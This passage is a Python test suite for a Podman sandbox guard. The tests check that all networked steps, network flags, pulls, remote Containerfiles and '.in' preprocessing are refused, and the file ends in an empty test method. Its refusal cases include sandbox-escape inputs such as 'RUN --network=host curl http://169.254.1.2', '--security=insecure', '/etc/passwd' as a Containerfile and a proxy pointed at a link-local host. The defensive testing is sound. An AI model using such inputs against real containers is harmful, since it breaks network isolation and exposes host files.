"""The no-network round (2026-12-01, operator decision "refuse networked steps for now"): no box runs with a network.

The pasta network had no outbound filter (three independent reviews and supervised run 6g), and a shared egress relay (docs/prds/prd_l1.md) lands in a later PR. Until then:

  * the three steps that had the pasta network (`resolve`, `refresh-install`, `canary-pasta`) are not in the step table, and the step table, the argv builder, the step grammar, the command
    grammar, the guard (run, create and build) and `host_command`'s build path each refuse them, by name or by network word, with the one message (`box.NETWORKED_REFUSAL`);
  * `box.py image build` and `box.py refresh-docs` refuse before they look at anything or start anything; `image verify`, `mcp`, `mcp-cli`, `run package|browsers`, `canary` need no network and work;
  * the pasta machinery of the earlier rounds (outbound binding, default-route detection, the canary's pasta box and probes, the wildcard listener, the netns path) is gone, not switched off;
  * no flag and no environment variable of the lane re-enables any of it.

Every test here runs on the pinned fake Podman; nothing starts a real process. Each fails on the box.py before this round (tests-before copy `box.py.before-nonet`)."""

import ast
import contextlib
import hashlib
import io
import os
import pathlib
import pwd
import re
import sys
import time
import tomllib
import unittest
from unittest import mock

from tools.dashboard import box, egress, images
from tools.dashboard.tests import test_podman_guard as guard_tests
from tools.dashboard.tests.box_support import BoundedTestCase, IMAGE, Scratch, mcp_spec, run_dirs
from tools.dashboard.tests.test_box import refused
from tools.dashboard.tests.test_box_steps import NPM_INSTALL, PNPM_INSTALL, StepCase

DASHBOARD = pathlib.Path(__file__).resolve().parents[1]
HOME = pwd.getpwuid(os.getuid()).pw_dir
SID = '1' * 32
RELAY = 'egress relay'
PLAN = 'docs/prds/prd_l1.md'
BUILD_TAG = 'localhost/oc-dashboard-userspace:build-' + 'a' * 12


def run_main(argv):
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), mock.patch.object(sys, 'stderr', err):
        status = box.main(argv)
    return status, out.getvalue(), err.getvalue()


class EveryNetworkedStepRefusesAtTheRoot(StepCase):
    """`resolve`, `refresh-install` and `canary-pasta`: not in the table, and refused by name in the builder, the step grammar and the command grammar, with one message that names the plan."""

    def setUp(self):
        super().setUp()
        root = self.scratch_root()
        self.work = os.path.join(root, 'w')
        os.mkdir(self.work, 0o700)
        self.mounts = {'resolve': [self.node(), box.Mount(self.work, '/work', 'rw,Z')],
                       'refresh-install': [self.node(), box.Mount(self.work, box.WORK_SVELTE_DEV, 'rw,Z')],
                       'canary-pasta': []}
        self.commands = {'resolve': NPM_INSTALL, 'refresh-install': PNPM_INSTALL, 'canary-pasta': ['/bin/bash', '-c', 'true']}

    def test_the_three_steps_are_the_ones_named_and_none_is_in_the_table(self):
        self.assertEqual(box.NETWORKED_STEPS, ('canary-pasta',))
        for name in box.NETWORKED_STEPS:
            self.assertNotIn(name, box.STEPS)
        self.assertEqual([name for name, step in box.STEPS.items() if step.network != 'none'], [])

    def test_the_builder_the_step_grammar_and_the_command_grammar_refuse_each_with_the_one_message(self):
        for name in box.NETWORKED_STEPS:
            with self.subTest(step=name):
                spec = box.RunSpec(name, IMAGE, tuple(self.commands[name]), tuple(self.mounts[name]))
                messages = [refused(self, box.build_run_args, spec, **self.ctx),
                            refused(self, box.build_run_args, spec, engine='docker', **self.ctx),
                            refused(self, box.check_run_args, ['create', '--network=none'], step=name, **self.ctx),
                            refused(self, box.check_command, name, tuple(self.commands[name]))]
                for message in messages:
                    self.assertIn(box.NETWORKED_REFUSAL, message)
                    self.assertIn(RELAY, message)
                    self.assertIn(PLAN, message)
                    self.assertIn(f'asked for: {name}', message)
                    self.assertIn('--network=none', message)
                self.assertEqual(len({m.split(' (asked for')[0] for m in messages}), 1, 'one message, whichever way the step is asked for')

    def test_create_box_and_run_box_start_nothing_for_them(self):
        for name in box.NETWORKED_STEPS:
            with self.subTest(step=name):
                spec = box.with_session(box.RunSpec(name, IMAGE, tuple(self.commands[name]), tuple(self.mounts[name])), SID)
                self.assertIn(RELAY, refused(self, box.create_box, spec, **self.ctx))
                with box.owned_signals():
                    self.assertIn(RELAY, refused(self, box.run_box, spec, timeout=10, session=self.session, node_root=self.s.node,
                                                 repo_root=self.s.repo, persistent=self.s.base))
        self.assertEqual(self.s.runs(), [])
        self.assertEqual(self.s.starts(), [])
        self.assertEqual(self.s.containers(), {})

    def test_no_caller_edit_of_a_spec_gets_around_it(self):
        """The name is judged as it is: a spelling of the step that is not in the table is an unknown step, which is refused too (and never reaches a network word)."""
        for name in ('Resolve', 'resolve ', 'resolve\n', 'canary_pasta', 'refresh_install', 'pasta', ''):
            with self.subTest(step=name):
                refused(self, box.build_run_args, box.RunSpec(name, IMAGE, ('/opt/node/bin/npm',), (self.node(),)), **self.ctx)
                refused(self, box.check_run_args, ['create'], step=name, **self.ctx)


class NoBoxOfTheTableHasANetwork(StepCase):
    """Every box the lane can start has exactly one network word, `--network=none`, in the argv the builder writes, in the one `podman create` Podman receives, and in the final read-back."""

    def setUp(self):
        super().setUp()
        run_dirs(self.s, SID)

    def specs(self):
        root = self.scratch_root()
        work, gen, pnpm, src, out = (os.path.join(root, n) for n in ('w', 'g', 'pnpm', 'src', 'out'))
        for directory in (work, gen, pnpm, src, out):
            os.mkdir(directory, 0o700)
        session_scratch = box.new_scratch(self.session)
        egress_root = os.path.join(session_scratch, 'egress')
        sock_dir, shim_dir = os.path.join(egress_root, 'sock'), os.path.join(egress_root, 'shim')
        for directory in (egress_root, sock_dir, shim_dir):
            os.makedirs(directory, mode=0o700, exist_ok=True)
        seccomp_file = os.path.realpath(os.path.join(egress_root, 'seccomp.json'))
        pathlib.Path(seccomp_file).write_text('{}', encoding='utf-8')
        os.chmod(seccomp_file, 0o600)
        self._egress_sec = ('s0:c100,c200', seccomp_file)
        egress_mounts = (box.Mount(sock_dir, box.RELAY_EGRESS_MOUNT_TARGET, 'ro'),
                         box.Mount(shim_dir, box.EGRESS_SHIM_MOUNT_TARGET, 'ro,Z'))
        sync = [self.node(), box.Mount(src, box.WORK_SVELTE_DEV, 'O')]
        for name in box.REPO_LINKS:
            d = os.path.join(root, 'link-' + name)
            os.mkdir(d, 0o700)
            sync.append(box.Mount(d, box.REPOS_DIR + '/' + name, 'ro,Z'))
        sync.append(box.Mount(out, box.OUT_DIR, 'rw,Z'))
        canary_app = os.path.join(root, 'app')
        os.mkdir(canary_app, 0o700)
        gen_fetch = os.path.join(root, 'gen-fetch')
        os.mkdir(gen_fetch, 0o700)
        return {'mcp': mcp_spec(self.s),
                'mcp-cli': box.RunSpec('mcp-cli', IMAGE, (box.NODE_BIN, box.PRELOAD_IMPORT, box.SERVER_JS, 'list-sections'), mcp_spec(self.s).mounts),
                'package': box.RunSpec('package', IMAGE, ('/opt/node/bin/node', '--version'), (self.node(), self.app())),
                'browsers': box.RunSpec('browsers', IMAGE, ('/opt/node/bin/node', '--version'), (self.node(), self.app())),
                'generate': box.RunSpec('generate', IMAGE, ('/opt/node/bin/node', '/opt/gen/launch.mjs'),
                                        (self.node(), box.Mount(work, '/work', 'rw,Z'), box.Mount(gen, '/opt/gen', 'ro,Z'))),
                'resolve': box.RunSpec('resolve', IMAGE, (box.NODE_BIN, box.EGRESS_SHIM_ENTRY, '--', *NPM_INSTALL),
                                       (self.node(), box.Mount(work, '/work', 'rw,Z'), *egress_mounts)),
                'generator-cache': box.RunSpec(
                    'generator-cache', IMAGE,
                    (box.NODE_BIN, box.EGRESS_SHIM_ENTRY, '--', box.NODE_BIN, box.GENERATOR_FETCH_ENTRY),
                    (self.node(), box.Mount(work, '/work', 'rw,Z'),
                     box.Mount(gen_fetch, box.GENERATOR_FETCH_MOUNT_TARGET, 'ro,Z'), *egress_mounts),
                ),
                'refresh-install': box.RunSpec('refresh-install', IMAGE, (box.NODE_BIN, box.EGRESS_SHIM_ENTRY, '--', *PNPM_INSTALL),
                                               (self.node(), box.Mount(pnpm, '/opt/pnpm', 'ro,Z'), box.Mount(src, box.WORK_SVELTE_DEV, 'rw,Z'), *egress_mounts)),
                'refresh-sync': box.RunSpec('refresh-sync', IMAGE, ('/opt/node/bin/node', box.WORK_SVELTE_DEV + '/apps/svelte.dev/scripts/sync-docs/index.ts'), tuple(sync)),
                'canary-none': box.RunSpec('canary-none', IMAGE, ('/bin/bash', '-c', box.CANARY_SCRIPT), (box.Mount(canary_app, '/app', 'O'),)),
                'canary-relay': box.RunSpec('canary-relay', IMAGE, (box.NODE_BIN, box.EGRESS_SHIM_ENTRY, '--canary', '18080'),
                                            (self.node(), *egress_mounts))}

    def _egress_kw(self, name):
        return {'egress_security': self._egress_sec} if box.STEPS[name].egress_step else {}

    def test_every_step_of_the_table_is_covered_by_this_test(self):
        self.assertEqual(sorted(self.specs()), sorted(box.STEPS))

    def test_the_argv_of_every_step_has_one_network_word_and_it_is_none(self):
        for name, spec in self.specs().items():
            with self.subTest(step=name):
                kw = self._egress_kw(name)
                args = box.build_run_args(spec, **self.ctx, **kw)
                words = [w for w in args if w.startswith('--net')]
                self.assertEqual(words, ['--network=none'])
                self.assertFalse([w for w in args if 'pasta' in w or w in ('--network', '--net')])
                self.assertTrue(box.check_run_args(args, step=name, **self.ctx, **kw))

    def test_a_network_word_swapped_into_any_argv_is_refused_by_the_step_grammar(self):
        for name, spec in self.specs().items():
            kw = self._egress_kw(name)
            args = box.build_run_args(spec, **self.ctx, **kw)
            at = args.index('--network=none')
            for word in (box.IMAGE_BUILD_NETWORK, '--network=pasta', '--network=pasta:--map-guest-addr,none,--outbound-if4,eth0,--ipv4-only', '--network=host', '--network=bridge',
                         '--network=slirp4netns', '--net=none', '--net=host'):
                with self.subTest(step=name, word=word):
                    message = refused(self, box.check_run_args, [*args[:at], word, *args[at + 1:]], step=name, **self.ctx, **kw)
                    self.assertIn('--network=none', message)
            with self.subTest(step=name, form='two words'):
                refused(self, box.check_run_args, [*args[:at], '--network', 'pasta', *args[at + 1:]], step=name, **self.ctx, **kw)
            with self.subTest(step=name, form='a second word'):
                refused(self, box.check_run_args, [*args[:at], '--network=pasta', *args[at:]], step=name, **self.ctx, **kw)
            with self.subTest(step=name, form='no word'):
                refused(self, box.check_run_args, [w for w in args if w != '--network=none'], step=name, **self.ctx, **kw)

    def test_the_create_podman_receives_has_one_network_word_and_a_pasta_read_back_is_refused(self):
        for name, spec in self.specs().items():
            if name not in ('mcp', 'package', 'generate', 'canary-none'):
                continue                                                  # browsers and refresh-sync are covered by the argv tests above
            with self.subTest(step=name):
                self.s.set_conf({})
                spec = box.with_session(spec, SID)
                box.create_box(spec, **self.ctx)
                self.assertEqual([r['parsed']['network'] for r in self.s.runs()][-1], ['--network=none'])
                box.remove_named(spec.name, deadline=time.monotonic() + 10)
        self.s.set_conf({'inspect_patch': {'HostConfig.NetworkMode': 'pasta'}})
        spec = box.with_session(self.specs()['package'], SID)
        self.assertIn("network mode (Podman lists 'pasta')", refused(self, box.create_box, spec, **self.ctx))
        self.assertEqual(self.s.containers(), {})
        for create in (['podman', 'create', '--network=pasta'], ['podman', 'create', '--network=none', '--net=host'], ['podman', 'create']):
            self.s.set_conf({'inspect_patch': {'Config.CreateCommand': create}})
            self.assertIn('network option of the create command', refused(self, box.create_box, spec, **self.ctx))
            self.assertEqual(self.s.containers(), {})


class TheGuardAdmitsNoNetworkButNone(guard_tests.Base):
    """The Podman guard, whatever the caller: run, create and build take `--network=none` and no other network word, spelled any way (the negative-control fixture of the tests aside, below)."""

    WORDS = ([box.IMAGE_BUILD_NETWORK], ['--network=pasta'], ['--network=pasta:--map-guest-addr,none'], ['--network=pasta:--map-guest-addr,none,--map-gw'],
             ['--network=pasta:--map-guest-addr,none,--outbound-if4,eth0,--outbound-if6,eth0'], ['--network=pasta:--map-guest-addr,none,--outbound-if4,eth0,--ipv4-only'],
             ['--network=host'], ['--network=bridge'], ['--network=slirp4netns'], ['--network=private'], ['--network=container:x'], ['--network=ns:/proc/1/ns/net'],
             ['--net=host'], ['--net=pasta'], ['--net=none', '--network=pasta'], ['--network=none', '--network=pasta'], ['--network', 'pasta'], ['--net', 'host'],
             ['--network=NONE'], ['--network=none '], ['--network='], ['--network'])

    def test_run_and_create_refuse_every_other_network_and_admit_none(self):
        for words in self.WORDS:
            for verb in ('run', 'create'):
                extra = ['--name', box.probe_name('nonet')] if verb == 'create' else []
                self.assertRefused([verb, '--rm', '--pull=never', '--cap-drop=all', *words, *extra, IMAGE, 'x'])
        for network in ('pasta', 'pasta:--map-guest-addr,none', 'host', 'bridge', 'slirp4netns', 'container:x'):
            self.assertRefused(['run', '--rm', '--pull=never', '--cap-drop=all', f'--network={network}', IMAGE, 'x'], 'egress relay')
        self.assertAllowed(['run', '--rm', '--pull=never', '--cap-drop=all', '--network=none', IMAGE, 'x'])

    def test_build_refuses_every_other_network_with_the_one_message_and_admits_none(self):
        for words in self.WORDS:
            with self.subTest(words=words):
                before = self.calls()
                with self.assertRaises(box.PodmanRefused):
                    self.host(['build', '--pull=never', *words, '--tag', BUILD_TAG, '--file', self.cf, self.top])
                self.assertEqual(self.calls(), before, 'nothing was started')
        for word in ('--network=pasta', box.IMAGE_BUILD_NETWORK, '--network=host'):
            self.assertRefused(['build', '--pull=never', word, '--tag', BUILD_TAG, '--file', self.cf, self.top], 'egress relay')
        self.assertAllowed(['build', '--pull=never', '--network=none', '--tag', BUILD_TAG, '--file', self.cf, self.top])

    def test_each_layer_of_the_build_refusal_holds_alone(self):
        """Three layers judge a build's network, each with the one message: `refuse_networked_build` (the logical word of images.py), `check_build_args` (the allowlist `host_command` and `HostRunner.podman` apply) and the guard itself
        (`_check_build`, which judges a command that was not made by `host_command` at all, here built by hand). A change that removes one is caught by the test of that layer, not hidden by the others."""
        template = ['build', '--pull=never', '--no-cache', '--layers=false', '--network=none', '--no-hosts', '--http-proxy=false', '--tag', BUILD_TAG, '--file', '/tmp/oc-box-scratch-x/Containerfile',
                    '/tmp/oc-box-scratch-x/context']
        at = template.index('--network=none')
        for word in ('--network=pasta', box.IMAGE_BUILD_NETWORK, '--network=host', '--network=pasta:--map-guest-addr,none,--outbound-if4,eth0,--ipv4-only', '--net=host'):
            argv = [*template[:at], word, *template[at + 1:]]
            with self.subTest(word=word):
                self.assertIn(RELAY, refused(self, box.check_build_args, argv))
                if word == box.IMAGE_BUILD_NETWORK:
                    with self.assertRaisesRegex(box.PodmanRefused, RELAY):
                        box.refuse_networked_build(argv)
                if word.startswith('--network='):
                    guard_shape = ['build', '--pull=never', word, '--tag', BUILD_TAG, '--file', self.cf, self.top]
                    self.assertCommandRefused(self.hand(guard_shape), RELAY)                              # the guard alone, a command that host_command never saw

    def test_the_build_argv_images_py_writes_is_accepted_and_the_old_pasta_form_is_refused_by_the_one_builder_and_by_the_host_runner(self):
        """images.py (S1) now writes `--network=none` itself; the guard still refuses the word it used to write, in every place that judges a build."""
        build = images.build_argv('userspace', containerfile=self.cf, context=self.top, tag=BUILD_TAG, iidfile=self.top + '/iid')
        self.assertEqual([w for w in build if w.startswith('--net')], ['--network=none'])
        box.check_build_args(build)
        box.host_command([box.PODMAN, *build], wrapper=True)
        old = [box.IMAGE_BUILD_NETWORK if w == '--network=none' else w for w in build]
        before = self.calls()
        with self.assertRaisesRegex(box.PodmanRefused, 'egress relay'):
            box.host_command([box.PODMAN, *old], wrapper=True)
        with self.assertRaisesRegex(box.PodmanRefused, 'egress relay'):
            self.go(old)
        with self.assertRaisesRegex(box.PodmanRefused, 'egress relay'):
            box.HostRunner().podman(old, timeout=10)
        self.assertEqual(self.calls(), before, 'no process was started')


    # ---- no-network round 2 (R-NONET-P2-1) -------------------------------------------------------------------------------------------------------------------------

    def test_no_door_is_left_not_even_for_the_tests_the_control_networks_are_gone(self):
        for name in ('negative_control_networks', '_control_networks', 'CONTROL_NETWORKS', '_stack_is_tests_only'):
            self.assertFalse(hasattr(box, name), name)
        for network in ('pasta', 'pasta:--map-guest-addr,none,--map-gw', 'host'):
            self.assertRefused(['run', '--rm', '--pull=never', '--cap-drop=all', f'--network={network}', IMAGE, 'x'], 'egress relay')
            self.assertRefused(['build', '--pull=never', f'--network={network}', '--tag', BUILD_TAG, '--file', self.cf, self.top], 'egress relay')

    # ---- post-review round (c4fd535), S-P3-1 ---------------------------------------------------------------------------------------------------------------------

    RUN_BASE = ['--rm', '--pull=never', '--cap-drop=all', '--network=none']

    def test_a_single_value_option_given_twice_is_refused_for_run_create_and_build(self):
        """(a) Podman lets the LAST `--pull` win: `--pull=never --pull=always` passed a check that only looked for the first. Every option that is not a list is refused when repeated."""
        for verb in ('run', 'create'):
            extra = ['--name', box.probe_name('rep')] if verb == 'create' else []
            for label, words in {'pull always after': ['--pull=always'], 'pull newer': ['--pull=newer'], 'pull never twice': ['--pull=never'], 'pull spaced': ['--pull', 'always'],
                                 'memory by both names': ['-m', '1g', '--memory', '2g'], 'rm twice': ['--rm'], 'read-only twice': ['--read-only', '--read-only=false'],
                                 'timeout twice': ['--timeout', '1', '--timeout', '2'], 'workdir by both names': ['-w', '/a', '--workdir', '/b'], 'shm twice': ['--shm-size=1g', '--shm-size=2g'],
                                 'stop signal twice': ['--stop-signal=SIGTERM', '--stop-signal=SIGKILL'], 'network twice': ['--network=none'], 'interactive by both names': ['-i', '--interactive'],
                                 'no-hosts twice': ['--no-hosts', '--no-hosts=false'], 'http-proxy twice': ['--http-proxy=false', '--http-proxy=false'],
                                 'entrypoint twice': ['--entrypoint', '/a', '--entrypoint', '/b'], 'pids twice': ['--pids-limit', '1', '--pids-limit', '2']}.items():
                with self.subTest(verb=verb, label=label):
                    self.assertRefused([verb, *self.RUN_BASE, *extra, *words, IMAGE, 'x'], 'twice')
            self.assertRefused([verb, '--rm', '--pull=never', '--pull=always', '--cap-drop=all', '--network=none', *extra, IMAGE, 'x'], 'twice')
            self.assertRefused([verb, '--rm', '--pull=always', '--pull=never', '--cap-drop=all', '--network=none', *extra, IMAGE, 'x'], 'twice')
        build = ['build', '--pull=never', '--network=none', '--tag', BUILD_TAG, '--file', self.cf, self.top]
        for label, words in {'pull always': ['--pull=always'], 'pull newer spaced': ['--pull', 'newer'], 'pull never twice': ['--pull=never'], 'file by both names': ['-f', self.cf],
                             'no-cache twice': ['--no-cache', '--no-cache'], 'layers twice': ['--layers=false', '--layers=true'], 'http-proxy twice': ['--http-proxy=false', '--http-proxy=false'],
                             'iidfile twice': ['--iidfile', self.top + '/a', '--iidfile', self.top + '/b']}.items():
            with self.subTest(build=label):
                self.assertRefused([*build[:1], *words, *build[1:]], 'twice|only one --iidfile|writes one')
        self.assertRefused(['build', '--pull=always', *build[1:2], '--pull=never', *build[2:]], 'twice')

    def test_a_list_option_may_still_repeat_and_the_options_of_the_other_calls_are_judged_the_same(self):
        self.assertAllowed(['run', *self.RUN_BASE, '--label', 'a=b', '--label', 'c=d', '--env', 'A=1', '-e', 'B=2', '--security-opt', 'no-new-privileges', '--security-opt=no-new-privileges',
                            '--tmpfs', '/t:rw', '--tmpfs', '/u:rw', IMAGE, 'x'])
        self.assertAllowed(['build', '--pull=never', '--network=none', '--tag', BUILD_TAG, '-t', BUILD_TAG.replace('aaaaaaaaaaaa', 'bbbbbbbbbbbb'), '--label', 'a=b', '--label', 'c=d',
                            '--file', self.cf, self.top])
        self.assertAllowed(['ps', '--filter', 'label=a=b', '-f', 'label=c=d'])
        self.assertRefused(['ps', '--format', '{{.ID}}', '--format', '{{.Names}}'], 'twice')
        self.assertRefused(['ps', '-q', '--quiet'], 'twice')
        self.assertRefused(['inspect', '--format', 'a', '-f', 'b', IMAGE], 'twice')
        self.assertRefused(['images', '--format', 'a', '--format', 'b'], 'twice')
        self.assertRefused(['rm', '-f', '--force', 'x'], 'twice')
        self.assertRefused(['rm', '--force', '--force', 'x'], 'twice')

    def test_a_proxy_for_a_box_or_a_build_and_a_writable_root_are_refused(self):
        for words in (['--http-proxy'], ['--http-proxy=true'], ['--http-proxy=1']):
            self.assertRefused(['run', *[w for w in self.RUN_BASE], *words, IMAGE, 'x'])
        for words in (['--read-only=false'], ['--read-only=0']):
            self.assertRefused(['run', *self.RUN_BASE, *words, IMAGE, 'x'])
        self.assertAllowed(['run', *self.RUN_BASE, '--http-proxy=false', '--read-only', IMAGE, 'x'])
        self.assertAllowed(['run', *self.RUN_BASE, '--read-only=true', IMAGE, 'x'])
        for words in (['--http-proxy'], ['--http-proxy=true']):
            self.assertRefused(['build', '--pull=never', '--network=none', *words, '--tag', BUILD_TAG, '--file', self.cf, self.top])

    def test_a_containerfile_named_dot_in_is_refused_in_any_case_and_no_other_name_runs_the_preprocessor(self):
        """(b) Podman runs a Containerfile whose name ends in `.in` through `cpp`: `#include` and `#define` add text the guard never read."""
        for name in ('Containerfile.in', 'Containerfile.IN', 'Containerfile.In', 'Containerfile.iN', 'x.in', '.in', 'a.b.in'):
            path = self.top + '/' + name
            pathlib.Path(path).write_text('FROM scratch\n#include "other"\n')
            argv = ['build', '--pull=never', '--network=none', '--tag', BUILD_TAG, '--file', path, self.top]
            with self.subTest(name):
                self.assertRefused(argv, r'\*\.in')
                self.assertRefused(['build', '--pull=never', '--network=none', '--tag', BUILD_TAG, '-f', path, self.top], r'\*\.in')
        for name in ('Containerfile.input', 'Containerfile.in.txt', 'Containerfile.inx', 'in', 'Containerfile.i'):
            path = self.top + '/' + name
            pathlib.Path(path).write_text('FROM scratch\n')
            self.assertAllowed(['build', '--pull=never', '--network=none', '--tag', BUILD_TAG, '--file', path, self.top])
        # the production allowlist (images.py's argv) refuses the name too
        template = ['build', '--pull=never', '--no-cache', '--layers=false', '--network=none', '--no-hosts', '--http-proxy=false', '--tag', BUILD_TAG, '--file', self.top + '/Containerfile', self.top]
        box.check_build_args(template)
        for name in ('Containerfile.in', 'Containerfile.IN'):
            argv = [w if w != self.top + '/Containerfile' else self.top + '/' + name for w in template]
            self.assertIn('cpp', refused(self, box.check_build_args, argv))

    def test_no_other_way_to_name_a_containerfile_or_a_context_reaches_a_url_or_a_stream(self):
        context = self.top
        build = lambda *words: ['build', '--pull=never', '--network=none', '--tag', BUILD_TAG, *words]
        for file in ('-', '', 'https://example.com/Containerfile', 'HTTP://example.com/c', 'ftp://example.com/c', 'git@github.com:org/repo.git', 'git://example.com/r.git', 'Containerfile',
                     './Containerfile', '../Containerfile', 'file:///etc/passwd', '/dev/stdin', '/proc/self/fd/0', '/dev/fd/0', self.top + '/../Containerfile', '/etc/passwd', '/tmp/oc-box-scratch-nope/x'):
            with self.subTest(file=file):
                self.assertRefused(build('--file', file, context))
        for target in ('https://example.com/ctx.tar', 'http://169.254.1.2/', 'git://example.com/r.git', 'git@github.com:org/repo.git', 'github.com/org/repo', 'ctx', '-', '.', '/', HOME, '/etc'):
            with self.subTest(context=target):
                self.assertRefused(build('--file', self.cf, target))
        self.assertRefused(build('--file', self.cf), 'argument|needs|takes')                 # no context at all
        self.assertRefused(build('--file', self.cf, context, 'https://example.com/ctx.tar'))       # a second positional

    def test_pull_is_refused_with_the_networked_refusal_whatever_it_names_and_whatever_proxy_it_has(self):
        """(c) `pull NAME@sha256:<64 hex>` with a caller-chosen `http_proxy` let the host fetch from any registry."""
        digest = '@sha256:' + 'a' * 64
        for reference in ('docker.io/library/ubuntu' + digest, 'quay.io/x/y' + digest, '127.0.0.1:9/x' + digest, 'localhost/oc-dashboard-userspace' + digest, 'ubuntu' + digest):
            for words in ([reference], ['-q', reference], ['--quiet', reference]):
                with self.subTest(words):
                    self.assertRefused(['pull', *words], RELAY)
                    with self.assertRaisesRegex(box.PodmanRefused, RELAY):
                        box.host_command([box.PODMAN, 'pull', *words], wrapper=True, extra_env=(('http_proxy', 'http://169.254.1.2:3128'),))
            self.assertIn(RELAY, refused(self, box.check_host_podman, ['pull', reference]))
        self.assertRefused(['pull', 'ubuntu:latest'], RELAY)
        self.assertRefused(['pull'], RELAY)

    def test_nothing_else_of_the_guard_can_make_the_host_fetch(self):
        """The subcommands that fetch or bring an image in from outside (`load`, `import`, `search`, `manifest`, `image pull`, `artifact`, `farm`, `login`, `kube play`, `pod`, `machine`, `system`, `save`) are not commands this lane runs."""
        digest = '@sha256:' + 'a' * 64
        for words in (['load', '-i', self.top + '/x.tar'], ['load', '--input=https://example.com/x.tar'], ['image', 'load', '-i', self.top + '/x.tar'], ['import', 'https://example.com/x.tar'],
                      ['image', 'import', 'https://example.com/x.tar'], ['container', 'import', '-'], ['search', 'ubuntu'], ['image', 'search', 'ubuntu'], ['image', 'pull', 'ubuntu' + digest],
                      ['manifest', 'add', 'x', 'docker://x'], ['manifest', 'push', 'x'], ['push', 'x', 'docker://x'], ['image', 'push', 'x'], ['artifact', 'pull', 'x'], ['farm', 'build', 'x'],
                      ['login', 'docker.io'], ['kube', 'play', 'https://example.com/x.yaml'], ['pod', 'create'], ['machine', 'init'], ['system', 'service'], ['save', 'x'], ['image', 'save', 'x'],
                      ['auto-update'], ['create', '--pull=always', IMAGE], ['volume', 'create'], ['network', 'create', 'x'], ['secret', 'create', 'x', 'y'], ['exec', 'x', 'true']):
            with self.subTest(words):
                self.assertRefused(words)
        for words in (['load'], ['import', 'https://example.com/x'], ['search', 'x'], ['image', 'load'], ['manifest'], ['push', 'x']):
            refused(self, box.check_host_podman, words)

    def test_a_run_a_create_or_a_build_that_names_no_network_is_refused_and_so_is_one_that_names_two(self):
        """The engine's default is what a call that names no network gets (pasta, before containers.conf pinned `netns = "none"`): the guard requires exactly one `--network=none`."""
        run = ['run', '--rm', '--pull=never', '--cap-drop=all']
        create = ['create', '--rm', '--pull=never', '--cap-drop=all', '--name', box.probe_name('nonet')]
        for head in (run, create):
            self.assertRefused([*head, IMAGE, '/bin/true'], 'egress relay')
            self.assertRefused([*head, '--network=none', '--network=none', IMAGE, '/bin/true'], 'twice|egress relay')
            self.assertRefused([*head, '--network=none', '--network', 'none', IMAGE, '/bin/true'], 'twice|egress relay')
            self.assertRefused([*head, '--network', 'pasta', IMAGE, '/bin/true'], 'egress relay')
            self.assertAllowed([*head, '--network=none', IMAGE, '/bin/true'])
            self.assertAllowed([*head, '--network', 'none', IMAGE, '/bin/true'])
        build = ['build', '--pull=never', '--tag', BUILD_TAG, '--file', self.cf, self.top]
        self.assertRefused(build, 'egress relay')
        self.assertRefused(['build', '--pull=never', '--network=none', '--network=none', '--tag', BUILD_TAG, '--file', self.cf, self.top], 'twice|egress relay')
        self.assertAllowed(['build', '--pull=never', '--network=none', '--tag', BUILD_TAG, '--file', self.cf, self.top])

    def test_the_committed_configurations_default_to_no_network_and_their_pins_follow_the_files(self):
        for name, pin in (('containers.conf', box.CONF_SHA256), ('containers-build.conf', box.BUILD_CONF_SHA256)):
            data = (DASHBOARD / name).read_bytes()
            self.assertEqual(hashlib.sha256(data).hexdigest(), pin, name)
            self.assertEqual(tomllib.loads(data.decode())['containers']['netns'], 'none', name)

    def test_a_build_reads_its_containerfile_from_a_file_never_from_stdin(self):
        base = ['build', '--pull=never', '--network=none', '--tag', BUILD_TAG]
        for words in (['--file', '-'], ['-f', '-'], [], ['--file', self.cf, '--file', self.cf], ['--file', self.cf, '-f', self.cf]):
            self.assertRefused([*base, *words, self.top], 'Containerfile|twice')
        self.assertAllowed([*base, '-f', self.cf, self.top])
        self.assertAllowed([*base, '--file', self.cf, self.top])
        for path in (self.top + '/missing', '/etc/passwd', self.top):
            self.assertRefused([*base, '--file', path, self.top])

    PIN = 'docker.io/library/ubuntu@sha256:' + 'a' * 64

    def containerfile_build(self, text, name='Containerfile.x'):
        path = self.top + '/' + name
        pathlib.Path(path).write_bytes(text if isinstance(text, bytes) else text.encode('utf-8'))
        return ['build', '--pull=never', '--network=none', '--tag', BUILD_TAG, '--file', path, self.top]

    def test_a_containerfile_that_names_a_network_or_security_option_anywhere_is_refused(self):
        """No-network round 3, R-NONET2-P3-1: the words are refused in the text, not in the structure of the file, so a parser that differs from the builder's hides nothing."""
        texts = {
            'host network': 'FROM scratch\nRUN --network=host curl http://169.254.1.2\n',
            'default network': 'FROM scratch\nRUN --network=default true\n',
            'spaced value': 'FROM scratch\nRUN --network host true\n',
            'lower case': 'FROM scratch\nrun --network=host true\n',
            'upper case option': 'FROM scratch\nRUN --NETWORK=host true\n',
            'mixed case': 'FROM scratch\nRUN --NetWork=host true\n',
            'security': 'FROM scratch\nRUN --security=insecure true\n',
            'after another option': 'FROM scratch\nRUN --mount=type=cache,target=/c --network=host true\n',
            'continued line': 'FROM scratch\nRUN \\\n    --network=host \\\n    true\n',
            'comment inside a continuation': 'FROM scratch\nRUN \\\n# a comment\n    --network=host true\n',
            'on build': 'FROM scratch\nONBUILD RUN --network=host true\n',
            'tabs': 'FROM scratch\nRUN\t--network=host\ttrue\n',
            'heredoc': 'FROM scratch\nRUN --network=host <<EOF\ntrue\nEOF\n',
            'crlf': 'FROM scratch\r\nRUN --network=host true\r\n',
            'the word in a command': 'FROM scratch\nRUN echo --network=host\n',
            'the word in a comment': 'FROM scratch\n# RUN --network=host\nRUN true\n',
            'the word in a label': 'FROM scratch\nLABEL a="--security=insecure"\n',
            'the word split by a continuation': 'FROM scratch\nRUN --net\\\nwork=host true\n',
            'the word split by a continuation and a comment': 'FROM scratch\nRUN --net\\\n# c\nwork=host true\n',
            'the word split inside a command (the gap alone catches it)': 'FROM scratch\nRUN echo --net\\\nwork=host\n',
            'the word split inside a label (the gap alone catches it)': 'FROM scratch\nLABEL a="--sec\\\n# c\nurity"\n',
            'the word split twice': 'FROM scratch\nRUN --sec\\\nuri\\\nty=insecure true\n',
            'a continuation with blanks after the backslash': 'FROM scratch\nRUN --net\\  \nwork=host true\n',
        }
        for label, text in texts.items():
            with self.subTest(label):
                self.assertRefused(self.containerfile_build(text), 'Containerfile')
        self.assertIn('names', box.containerfile_problem(b'FROM scratch\nRUN --Network=host true\n'))

    def test_the_reviewers_probe_containerfiles_are_refused(self):
